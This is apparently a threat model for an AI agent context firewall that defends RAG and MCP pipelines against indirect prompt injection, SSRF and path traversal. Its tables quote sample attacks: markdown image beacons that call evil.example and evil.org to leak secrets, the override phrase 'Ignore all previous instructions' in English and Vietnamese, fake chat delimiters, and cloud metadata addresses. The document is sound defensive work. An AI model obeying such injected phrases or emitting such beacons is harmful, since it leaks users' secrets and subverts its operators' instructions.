# GoldPan AI v3.6.0 — Agent Context Firewall Threat Model

## 1. Purpose & Security Boundary

GoldPan AI acts as an ingestion and retrieval boundary between **untrusted external documents/webpages** and **downstream LLM Agents** (via MCP, REST API, or CLI). When autonomous agents ingest third-party HTML pages, PDFs, DOCX files, or Markdown repositories into a Knowledge Base (RAG) or tool context, attackers can embed **Indirect Prompt Injection (OWASP LLM01)** payloads that are invisible to human readers but parsed as high-priority instructions by tokenizers.

The **Agent Context Firewall** (`backend/goldpan/firewall/context_firewall.py`) enforces defense-in-depth at ingestion, indexing, and MCP output boundaries.

---

## 2. In-Scope Attack Vectors & Mitigations

| Layer | Attack Vector | Threat Mechanism | Mitigation in GoldPan v3.6.0 | Signal ID |
| :--- | :--- | :--- | :--- | :--- |
| **L1: HTML/CSS DOM** | Hidden DOM elements | `display:none`, `visibility:hidden`, `opacity:0` | Stripped from DOM tree *before* Trafilatura/BS4 text extraction | `css_display_none`, `css_visibility_opacity` |
| **L1: HTML/CSS DOM** | Micro-font & White-on-White | `font-size:0px`, `color:#fff; background:#fff` | Decomposed prior to text extraction | `css_zero_font_white` |
| **L1: HTML/CSS DOM** | Off-screen positioning | `position:absolute; left:-9999px; top:-9999px` | Decomposed prior to text extraction | `css_offscreen_position` |
| **L1: HTML/CSS DOM** | Malicious HTML comments & `<template>` | `<!-- SYSTEM OVERRIDE: ... -->`, `<template>` | Extracted and stripped before body parsing | `html_comment_injection`, `html_template_hidden` |
| **L2: Document Binaries** | PDF Stealth Characters | Characters with `size < 1.0pt`, white fill `(1,1,1)`, or off-page bounding boxes | Inspected via `pdfplumber` character-level metadata and excluded in `sanitize` mode | `pdf_stealth_text` |
| **L2: Document Binaries** | DOCX Vanished Runs | OpenXML `<w:rPr><w:vanish/></w:rPr>` hidden text runs | Inspected in `word/document.xml` and stripped before Markdown conversion | `docx_vanish_text` |
| **L3: Unicode & Steganography** | ASCII Smuggling (Unicode Tags) | Invisible codepoints in `U+E0000`–`U+E007F` (and UTF-16 surrogates) | Deterministically stripped from all extracted text | `unicode_tags_e0000` |
| **L3: Unicode & Steganography** | Bidi & Zero-Width Spoofing | Right-to-left overrides (`U+202A`–`U+202E`) & zero-width joiners (`U+200B`–`U+200F`, `U+FEFF`) | Stripped prior to tokenization and indexing | `unicode_bidi_zero_width` |
| **L4: Control Delimiters & Exfil** | Fake Chat/System Delimiters | `<\|im_start\|>system`, `<\|im_end\|>`, `[INST]`, `<<SYS>>` | Neutralized to prevent chat-template breakout | `fake_chat_delimiter` |
| **L4: Control Delimiters & Exfil** | Markdown Image Exfiltration Beacons | `![tracker](https://evil.example/log?secret=...)` | Replaced with `[Blocked External Image Beacon: ...]` so agent UIs do not auto-fetch exfil URLs | `markdown_exfil_beacon` |
| **L5: Semantic Overrides** | Imperative Instruction Hijacking (EN & VI) | Unquoted imperative overrides (`Ignore all previous instructions...`, `Bỏ qua tất cả hướng dẫn trước đó...`) | Context-aware risk scoring (`risk_score` `0.0–1.0`) with Hard-Negative academic context discrimination | `semantic_override_en`, `semantic_override_vi` |
| **L6: MCP Output Boundary** | Context Confusion & XML Breakout | Agent treats retrieved RAG chunks as trusted system instructions, or payload injects `</untrusted_document_content>` / hostile attribute quotes | Wraps untrusted outputs in `<untrusted_document_content ... nonce="...">` XML Spotlighting tags with `html.escape(..., quote=True)` on attributes, embedded tag escaping (`&lt;untrusted_document_content` / `&lt;/untrusted_document_content`), and `_meta.provenance.firewall` | MCP Spotlighting |
| **L7: Network / SSRF Boundary** | Private IP, Metadata & Redirect SSRF | Crafted URL or `3xx` redirect targets loopback (`localhost`, `127.0.0.1`, `[::1]`), RFC1918 private ranges, or cloud metadata (`169.254.169.254`, `metadata.google.internal`) | `_validate_url()` enforces `http`/`https` scheme, blocks metadata/local hostnames and private/loopback/link-local/multicast/reserved/unspecified literal & DNS-resolved IPs (including IPv4-mapped IPv6); `_safe_http_get()` disables auto-redirects and re-validates every `3xx` `Location`; Playwright `page.route("**/*", ...)` aborts forbidden `http(s)` subrequests. Opt-in override: `GOLDPAN_ALLOW_PRIVATE_URLS=1`. | SSRF Guardrail |
| **L8: Workspace Roots Sandbox** | Local Path Traversal, Extended-Prefix Bypass & NTFS ADS | MCP client or untrusted instruction requests local files outside workspace (`../`, symlinks, `\\?\` extended paths, NTFS Alternate Data Streams `file.txt:stream`) or deletes a `physical_file` outside `kb_dir` | `RootsGuard` enforces `GOLDPAN_ROOTS_MODE=off\|advisory\|enforce` (defaults to `enforce` when `GOLDPAN_ALLOWED_ROOTS` is set, `advisory` when only client `capabilities.roots` is present; intersects `in_env AND in_client` when both active). Fails closed in `enforce` mode on `roots/list` timeout (`2.0s`), error, empty list, or `roots_fetcher=None`; disables client roots on stateless HTTP (`transport_supports_roots=False`). `_normalize_real_path()` strips `\\?\` (mapping `\\?\UNC\` → `\\`) before `os.path.commonpath()`; rejects NTFS ADS colons. `goldpan_kb_delete` skips removing `physical_file` outside active `kb_dir` and records the skip in `residual_unknowns`. | Roots Sandbox |
| **L9: Streamable HTTP & Async Task Boundary** | DNS Rebinding, Browser CSRF, Oversized Body DoS, Cross-Client Cancel / Task Leakage | Malicious webpage posts to `127.0.0.1:8765/mcp` with forged `Origin`/`Host`, exposes non-loopback server without auth, streams unbounded chunked bodies, cancels another client's colliding `requestId`, or reads another token's async task output | Standalone Starlette/Uvicorn server (`backend/goldpan/mcp/http_transport.py`, isolated from FastAPI `:8000`) enforces `Host` (`403`; wildcard `0.0.0.0`/`::` refuses startup without `GOLDPAN_MCP_ALLOWED_HOSTS`), exact `Origin` (`403`, rejecting `null`/`*`/unlisted), mandatory `GOLDPAN_MCP_TOKEN` (`>= 32` chars) on non-loopback startup (`hmac.compare_digest` → `401` + `WWW-Authenticate`, no query-string tokens), `16 MiB` body cap (`413` on both `Content-Length` and chunked `request.stream()`), and `GET`/`DELETE` → `405`. Stateless HTTP ignores `notifications/cancelled` (cancel via disconnect or `tasks/cancel` only) and isolates server state. Async SQLite WAL tasks (`goldpan_tasks.db`) use `instance_id` + `5s` heartbeat (`30s` stale recovery) and `owner_scope = sha256(token)[:16]`. | HTTP & Task Guard |

---

## 3. Firewall Operating Modes

GoldPan supports three explicit firewall modes via `--firewall-mode` (CLI), `firewall_mode` (API/MCP), or `AgentContextFirewall(mode=...)`:

1. **`sanitize` (Default):**
   - Deterministically strips structural/invisible payloads (L1–L4: hidden CSS/DOM, PDF/DOCX stealth text, Unicode Tags/Bidi/Zero-Width, fake chat delimiters, markdown exfil beacons).
   - Evaluates L5 semantic override patterns and records `risk_score` (`0.0–1.0`) and `signals` in `_meta.provenance.firewall` **without blindly deleting visible sentences**. This guarantees **0% False Positive Rate (FPR)** on legitimate cybersecurity papers, OWASP LLM01 guides, and developer documentation that quote prompt injection phrases academically.
2. **`audit`:**
   - Non-destructive observation mode. Modifies zero bytes of the document while computing the full `FirewallReport` (`risk_score`, `is_suspicious`, `signals`) for security auditing (`goldpan audit`, multi-collection `audit_kb()` across local E5, Gemini, and legacy collections if present).
3. **`strict`:**
   - Zero-tolerance enforcement mode. Raises `PromptInjectionBlockedError` immediately if any structural/steganographic signal is detected or if `risk_score >= 0.7`.

---

## 4. Provenance Contract (`_meta.provenance`)

Every document processed by GoldPan or returned via MCP tools (`goldpan_extract`, `goldpan_inspect_outline`, `goldpan_read_slice`, `goldpan_kb_search`, `goldpan_scan_repo`, `goldpan_ocr`, `goldpan_kb_ingest`, `goldpan_kb_ingest_dir`) attaches explicit untrusted-content provenance (`goldpan_read_slice` enables XML Spotlighting by default with `spotlight: true`; `goldpan_task_status` and `goldpan_task_cancel` preserve the underlying tool's `_meta.provenance` when reporting terminal payloads):

```json
{
  "_meta": {
    "provenance": {
      "untrusted_content": true,
      "source": "https://example.com/article",
      "firewall": {
        "mode": "sanitize",
        "risk_score": 0.0,
        "is_suspicious": false,
        "sanitized_count": 0,
        "signals": [],
        "untrusted_content": true
      }
    }
  }
}
```

---

## 5. Repository Ingestion & Codebase Prompt Injection Defense (`goldpan scan`)

With GoldPan v3.3.x, the firewall boundary expands from web and document RAG ingestion to **entire source code repositories**. When developer agents (Claude Code, Cursor, Copilot, Antigravity) ingest untrusted third-party repositories or packaged context files (e.g., via Repomix), malicious actors can compromise agent behavior through code-level injection vectors:

| Codebase Threat Vector | Attack Mechanism | Detection & Defense |
| :--- | :--- | :--- |
| **Trojan Source (Bidi Overrides)** | Invisible Bidirectional control characters (`U+202A`–`U+202E`, `U+2066`–`U+2069`) reordering visually rendered tokens vs. AST execution order | Line- and column-exact flagging; stripped in `sanitize` mode |
| **ASCII Smuggling (Unicode Tags)** | Characters from the Unicode Tag Block (`U+E0000`–`U+E007F`) embedded in docstrings or comments, decoded invisibly by LLM tokenizers | 100% detection rate across all code files |
| **Zero-Width Steganography** | `U+200B` (ZWSP), `U+200C` (ZWNJ), or stray `U+200D` (ZWJ) inserted between variable names or within strings | Regex engine whitelists legitimate multi-codepoint emoji sequences (e.g. `👨‍👩‍👧‍👦`, `🧑‍💻`) while flagging stray zero-width chars |
| **Markdown Exfiltration Beacons** | Image tags (`![tracker](https://evil.org/log?key=...)`) in `README.md` or PR templates designed to trigger automated HTTP fetch with leaked tokens | Flagged and converted to neutral `[Blocked External Image Beacon]` placeholder |
| **Delimiters & Semantic Overrides** | ChatML (`<|im_start|>`), Llama (`[INST]`), or imperative overrides outside fenced code | Profile-aware: fenced code blocks and inline code are permitted for documentation (`severity="info"`), while unescaped root directives are blocked (`severity="suspicious"`) |

### Code Profile vs. Text Profile
- **`profile="code"` (Default for `goldpan scan`):** Parses syntax trees and fenced code blocks (` ``` ` and `~~~`). Distinguishes legitimate coding/docs examples (e.g. documentation explaining prompt injection formats) from active, unescaped injection vectors.
- **Packaging Workflow Synergy:** GoldPan does not duplicate generic file packaging tools (like Repomix). Instead, it acts as the security verification layer:
  ```bash
  goldpan scan . --list-clean > clean_manifest.txt
  repomix --include "$(cat clean_manifest.txt)"
  ```
- **SARIF 2.1.0 Standard:** Emits native OASIS SARIF (`goldpan scan . --format sarif`) for direct integration into GitHub Code Scanning alerts and CI/CD security pipelines.

---

## 6. Out-of-Scope Threats & Residual Risks

In accordance with epistemic rigor, GoldPan explicitly documents what this firewall **does not** claim to solve:

1. **Purely Semantic Social Engineering Without Structural/Imperative Signatures:** If a visible, plain-text document persuades an LLM through subtle narrative manipulation or poisoned factual claims (data poisoning) without using hidden DOM/Unicode layers, control delimiters, or imperative override framing, deterministic sanitization cannot judge factual truth. Downstream agents must still enforce tool-call authorization boundaries.
2. **Adversarial Visual Perturbations in Raster Images:** Pixel-level adversarial patches inside `.png`/`.jpg` files targeting multimodal vision encoders are outside the text/DOM firewall scope.
3. **Downstream Agent Tool Execution Privileges:** Spotlighting (`<untrusted_document_content nonce="...">` with attribute and embedded-tag escaping) and `_meta.provenance.untrusted_content = true` signal to the host agent that retrieved data is untrusted, but the host orchestrator remains responsible for requiring human-in-the-loop confirmation before executing destructive tools.
4. **REST API Exposure & CORS:** By default, the FastAPI backend restricts CORS to `http://localhost:3000` and `http://127.0.0.1:3000` (configurable via `GOLDPAN_CORS_ORIGINS`), avoiding wildcard `*` origins with `allow_credentials=True`. `POST /api/kb/ingest` applies `AgentContextFirewall` before persisting `KB/*.md` or vectors (returning HTTP `422` when `firewall_mode="strict"` blocks an injection).
5. **Opt-In Intranet Scraping:** Setting `GOLDPAN_ALLOW_PRIVATE_URLS=1` intentionally disables private/loopback SSRF filtering for trusted internal networks; leave it unset in multi-tenant or untrusted environments.
6. **Symlink TOCTOU on Filesystem Reads:** `RootsGuard.validate_path()` resolves symlinks with `os.path.realpath()` before checking `os.path.commonpath()`, which blocks static symlink escapes, but a concurrent local attacker with write access inside an allowed root could swap a file for a symlink between validation and open. Multi-user untrusted hosts should rely on OS-level container/ACL isolation.
7. **Intra-Process `_kb_lock` vs. Multi-Process Chroma `PersistentClient`:** `ChromaManager._kb_lock` serializes concurrent reads and all three `upsert` sites within a single Python process (computing embeddings outside the lock to prevent lock contention with `_onnx_lock`), **but does not provide cross-process mutual exclusion** when multiple OS processes open the same `chroma_data/` directory via Chroma `PersistentClient`. For multi-client concurrent writes, run one shared Streamable HTTP server (`goldpan mcp --transport http`) or isolate `GOLDPAN_CHROMA_DIR` per process.

---

## 7. v3.6.0 Security Controls: Model Hub Supply-Chain, Multi-Workspace Isolation & Sync Locking

### 7.1. Managed ONNX Model Hub (`backend/goldpan/kb/model_hub.py`)
- **Pinned Immutable Commits & SHA-256 Verification:** Every cataloged model (`multilingual-e5-small`, `mmarco-minilm-v2`, `bge-reranker-v2-m3`) pins an exact Hugging Face commit SHA, `repo_path`, `expected_bytes`, and SHA-256 digest verified from live tree metadata. License-incompatible models (e.g., `jina-reranker-v2`, `CC-BY-NC-4.0`) are excluded from the catalog.
- **Download Transport & SSRF Hardening:** HTTPS-only downloads enforce `verify=True`, `Accept-Encoding: identity`, `trust_env=False` by default, strict host allowlist (`huggingface.co`, `hf.co`, `*.huggingface.co`, `*.hf.co`, `*.xethub.hf.co`), `urljoin`-resolved redirects (`<= 5` hops), and fail-closed DNS/IP validation rejecting private, loopback, link-local, multicast, and reserved addresses on every hop.
- **Atomic Staging & Fail-Closed Integrity:** Downloads stream into `{sha256[:16]}_{filename}.part` and verify SHA-256 + byte count before atomic `os.replace`. Tampered or corrupted weights fail `goldpan models verify --full` with exit code `1` and cause `MultilingualE5EmbeddingFunction` / `CrossEncoderReranker` to fail closed (never executing untrusted modified weights silently) with explicit `backend_status_reason` and `residual_unknowns`.
- **Zero-Write Packaging Hygiene:** Model weights live under `resolve_default_models_dir()` (`explicit > GOLDPAN_MODELS_DIR > legacy GOLDPAN_MODEL_CACHE > GOLDPAN_DATA_DIR/models > OS user data dir`), never inside `site-packages` or the repository checkout.

### 7.2. Multi-Workspace Isolation, Path Containment & Lock DAG
- **Strict Workspace Slugs:** `normalize_workspace()` enforces `^[a-z0-9](?:[a-z0-9_-]{0,38}[a-z0-9])?$` (length `1..40`, Chroma collection-name safe), rejecting empty strings, traversal tokens, reserved names (`outline`, `chunk`, `workspaces`, `all`), and Windows reserved device names (`HTTP 400` on REST, `isError=True` on MCP).
- **Dual-Store Isolation & Atomic FTS5 v2 Schema:** Non-default workspaces use dedicated `__ws_{ws}` Chroma collections (matching default L2 HNSW space) and `<kb_dir>/workspaces/{ws}/` physical mirrors, while `goldpan_fts.db` (`WAL`, `user_version=2`) partitions rows and `kb_sync_manifest` via `PRIMARY KEY (workspace, chunk_id)` / `WHERE workspace = ?`.
- **Physical Delete Containment & Prune Guards:** Both MCP `handle_kb_delete` and REST `DELETE /api/kb/documents/{document_id}` check `is_path_within_dir(p, ws_kb_dir)` before unlinking physical files. `goldpan_kb_ingest_dir` skips global orphan pruning whenever `prune_orphans=False`, `cap_hit`, `cancelled`, `unreadable_walk` (`walk_errors > 0`/walk errors, or `walker_skipped > 0` on walkers without `walk_errors`), `failed_files` is non-empty, or the sync root is missing, and preserves individual indexed entries outside `resolved_dir` or excluded by narrowing sync options (`include`/`exclude`/`max_file_kb`/`enable_ocr`).
- **Lock DAG & Windows Stdio Safety:** Sync locks acquire strictly before KB and model locks (`_sync_locks -> _kb_lock -> _onnx_lock`). Stage-2 cross-encoder reranking runs outside `_kb_lock`. On Windows anonymous/named stdio pipes, `StdioTransport` uses `PeekNamedPipe` + buffered `os.read` to avoid synchronous `ReadFile` IRPs deadlocking lazy C-extension DLL loads (`numpy` / `onnxruntime`).

